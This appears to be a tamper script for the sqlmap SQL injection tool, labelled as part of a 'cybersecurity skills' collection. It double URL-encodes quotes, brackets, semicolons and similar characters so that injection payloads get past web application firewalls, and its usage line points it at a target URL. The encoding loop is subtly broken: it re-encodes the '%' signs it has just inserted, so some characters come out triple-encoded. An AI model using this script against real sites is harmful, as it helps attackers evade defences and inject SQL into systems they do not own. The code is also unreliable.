#!/usr/bin/env python
# claude-cybersecurity-skills sqlmap tamper: double URL-encode dangerous chars
# Bypasses WAFs that single-decode + check, double-decode + use
# Usage: sqlmap -u URL --tamper=ccs_double_url_encode

from urllib.parse import quote
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGH

# Chars that WAFs typically match
TARGET_CHARS = ['\'', '"', '<', '>', '(', ')', '#', ';', '%', '=', '&']


def dependencies():
    pass


def tamper(payload, **kwargs):
    """
    Single URL-encode → encode the % sign again → server double-decodes
    Many WAFs check after one decode round; backend uses after two.
    """
    if payload:
        for c in TARGET_CHARS:
            # %xx → %25xx
            encoded = quote(c, safe='')  # %27 for '
            double = '%25' + encoded[1:]  # %25 + 27 = %2527
            payload = payload.replace(c, double)

    return payload
